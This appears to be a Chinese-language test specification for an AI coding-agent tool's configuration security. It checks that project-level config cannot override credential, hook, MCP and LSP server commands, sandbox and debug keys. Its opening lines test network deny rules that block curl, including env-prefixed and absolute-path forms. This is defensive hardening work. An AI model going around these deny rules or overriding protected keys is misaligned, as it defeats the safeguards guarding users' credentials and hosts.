    - 绝对路径动词命中网络 deny：决策为 Deny（按 basename 识别动词，规则不被降级）
    - env 前缀 curl 不被放行：决策非 Allow（网络 deny 生效或被 Ask 拦截）

### Rule: security-keys — 安全敏感配置键

场景: 项目层无法覆盖安全键 等 6 项见证
  测试:
    过滤: test_project_cannot_override_security_keys
    过滤: test_all_credential_classes_security_sensitive
    过滤: test_bash_command_prefix_is_security_key
    过滤: test_hooks_command_family_is_security_key
    过滤: test_lsp_server_family_is_security_key
    过滤: test_mcp_server_family_is_security_key
    层级: 单元
  假设 项目层无法覆盖安全键：项目配置试图覆盖 provider API key、telemetry、audit、sandbox 强制、autoMode、 `permissions.mode`、checkpointing、`debug.dir` 与 `proxy.*` 家族；全部 provider 凭据类均敏感：`provider.<name>` 下的 api_key / api_key_env / auth_file / keyring / base_url；hooks 命令族是安全键：`shadow_hooks::HookEvent` 全事件词表
  当 项目层无法覆盖安全键：逐个询问 `project_can_override`；全部 provider 凭据类均敏感：逐个询问是否安全敏感与项目可否覆盖；bash 命令前缀是安全键：分类 `tools.bash.command_prefix`；hooks 命令族是安全键：对每个事件的 `command` 与 `prompt` 两形分类；LSP 服务器族是安全键：对 `lsp.servers.<name>.command` / `.env` / `.settings` / `.initialization_options` 分类；MCP 服务器族是安全键：对 `mcp.servers.<name>.command` / `.args` / `.env` / `.headers` / `.url` / `.transport` / `.trusted` 分类
  那么 以下各条同时成立：
    - 项目层无法覆盖安全键：全部为 false；非安全键（如 provider 默认项）仍可覆盖；`debug.dir` 是安全键（解析它会建目录、`0700` 并追加事件日志，属写入+改权限原语），同段的 `debug.level` / `debug.sample_interval_ms` 仍项目可覆盖
    - 全部 provider 凭据类均敏感：全部敏感且不可覆盖；端点覆盖（base_url）与密钥同威胁等级；非密钥项（如 model）仍可覆盖
    - bash 命令前缀是安全键：归入 BashCommandPrefix 且项目不可覆盖
    - hooks 命令族是安全键：两形均归入 HookCommand 并不可覆盖；相邻可观测键（url / timeout_ms / failure_policy / on_timeout）仍项目可覆盖
    - LSP 服务器族是安全键：整棵子树归入 LspServer 且项目不可覆盖；相邻非执行 `[lsp]` 键仍可覆盖
    - MCP 服务器族是安全键：整棵子树归入 McpServer（含项目自声明的 `trusted` 标志）且不可覆盖；相邻非执行键仍可覆盖

场景: sandbox 策略族是安全键 等 3 项见证
  测试:
    过滤: test_sandbox_policy_family_is_security_key
    过滤: test_lua_fs_roots_is_security_key
    过滤: test_security_key_policy_has_consumer
    层级: 单元
  假设 sandbox 与 lua 两组配置键；`shadow-config` 的 layers 生产源码
  当 sandbox 策略族是安全键：分类 `sandbox.enabled` 与 `sandbox.mode`；lua 文件系统根是安全键：分类 `lua.fs_roots` 与 `lua.enabled`；安全键策略有消费方：读取 `shadow-config` 的 layers 生产源码
  那么 以下各条同时成立：
    - sandbox 策略族是安全键：归入 SandboxPolicy 且不可覆盖；`sandbox.writable` / `sandbox.image` 仍可覆盖
    - lua 文件系统根是安全键：前者归入 LuaFsRoots 且不可覆盖，后者仍可覆盖
    - 安全键策略有消费方：它调用 `SecurityKeyPolicy::is_security_sensitive`（本 API 非死代码）
